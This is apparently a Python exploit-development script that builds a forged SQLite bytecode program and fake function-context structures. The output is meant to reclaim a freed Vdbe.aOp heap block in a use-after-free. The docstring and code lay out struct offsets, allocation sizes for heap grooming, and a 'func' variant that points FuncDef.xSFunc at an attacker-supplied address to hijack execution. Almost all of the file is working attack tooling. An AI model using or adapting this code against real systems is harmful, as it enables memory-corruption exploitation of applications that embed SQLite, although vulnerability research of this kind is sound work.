#!/usr/bin/env python3
"""mkforge.py - forged VdbeOp program + forged sqlite3_context/FuncDef blob.

The blob (2300 bytes) is the TEXT value that SQL turns into a 2302-byte
allocation (`SELECT X'<hex>' || ''` -> OP_Concat -> sqlite3VdbeMemGrow(pOut,
nByte+2) -> sqlite3DbMallocRawNN(db, 2302) -> XZone class 2560).  When that
allocation lands on the freed Vdbe.aOp block (2400 o block 2560), the victim
statement V executes this forged program.

VdbeOp layout (SQLite 3.54.0, SQLITE_ENABLE_STMT_SCANSTATUS): 40 bytes
  opcode u8 @0 ; p4type i8 @1 ; p5 u16 @2 ; p1,p2,p3 i32 @4,@8,@12 ;
  p4 u64 @16 ; nExec u64 @24 ; nCycle u64 @32
sqlite3_context: pOut@0 pFunc@8 pMem@16 pVdbe@24 iOp@32 isError@36 enc@40
  skipFlag@41 argc u16@42 argv@48
FuncDef: nArg i16@0 funcFlags@4 pUserData@8 pNext@16 xSFunc@24 xFinalize@32
  xValue@40 xInverse@48 zName@56 u@64 (72 bytes)

variants:
  func   : Integer r1, Integer r2, Integer r3,
           Function p2=1 p3=4 p4type=P4_FUNCCTX p4=aop+0x100 ; Halt
           ctx at aop+0x100 (pFunc=aop+0x180, argc=3), FuncDef at aop+0x180
           (nArg=3, xSFunc=probe) -> probe(ctx, 3, argv) called with
           0x4142 / 0x4344 / 0x4546 (the three VDBE registers).
  result : Integer 0x777 r1 ; ResultRow p1=1 p2=1 ; Halt
           -> sqlite3_step(V) returns SQLITE_ROW and sqlite3_column_int64(V,0)
           returns 0x777 (value read through the public API).
"""
import struct

OP_Integer, OP_Function, OP_Halt, OP_ResultRow = 72, 67, 71, 85
P4_FUNCCTX = -14
BLOB_N = 2300            # -> concat allocation request 2300+2 = 2302 -> bin 2560


def op(code, p1=0, p2=0, p3=0, p4type=0, p4=0, p5=0):
    b = bytearray(40)
    b[0] = code & 0xff
    b[1] = p4type & 0xff
    struct.pack_into('<H', b, 2, p5 & 0xffff)
    struct.pack_into('<I', b, 4, p1 & 0xffffffff)
    struct.pack_into('<I', b, 8, p2 & 0xffffffff)
    struct.pack_into('<I', b, 12, p3 & 0xffffffff)
    struct.pack_into('<Q', b, 16, p4 & 0xffffffffffffffff)
    return bytes(b)


def build(aop, probe, size=BLOB_N, variant='func'):
    buf = bytearray(size)
    if variant == 'func':
        ctx = aop + 0x100
        fd = aop + 0x180
        ops = [
            op(OP_Integer, p1=0x4142, p2=1),
            op(OP_Integer, p1=0x4344, p2=2),
            op(OP_Integer, p1=0x4546, p2=3),
            op(OP_Function, p2=1, p3=4, p4type=P4_FUNCCTX, p4=ctx),
            op(OP_Halt),
        ]
        for i, o in enumerate(ops):
            buf[i * 40:(i + 1) * 40] = o
        struct.pack_into('<Q', buf, 0x100 + 8, fd)      # ctx.pFunc
        struct.pack_into('<H', buf, 0x100 + 42, 3)      # ctx.argc
        struct.pack_into('<h', buf, 0x180, 3)           # FuncDef.nArg
        struct.pack_into('<Q', buf, 0x180 + 24, probe)  # FuncDef.xSFunc
    elif variant == 'result':
        ops = [
            op(OP_Integer, p1=0x777, p2=1),
            op(OP_ResultRow, p1=1, p2=1),
            op(OP_Halt),
        ]
        for i, o in enumerate(ops):
            buf[i * 40:(i + 1) * 40] = o
    else:
        raise SystemExit('unknown variant ' + variant)
    return bytes(buf)


if __name__ == '__main__':
    import sys
    # usage: mkforge.py AOP_ADDR PROBE_ADDR OUT.bin [func|result] [size]
    aop = int(sys.argv[1], 0)
    probe = int(sys.argv[2], 0)
    out = sys.argv[3]
    variant = sys.argv[4] if len(sys.argv) > 4 else 'func'
    size = int(sys.argv[5]) if len(sys.argv) > 5 else BLOB_N
    data = build(aop, probe, size, variant)
    open(out, 'wb').write(data)
    print('wrote %s (%d bytes, variant=%s, aop=0x%x probe=0x%x)' % (out, len(data), variant, aop, probe))
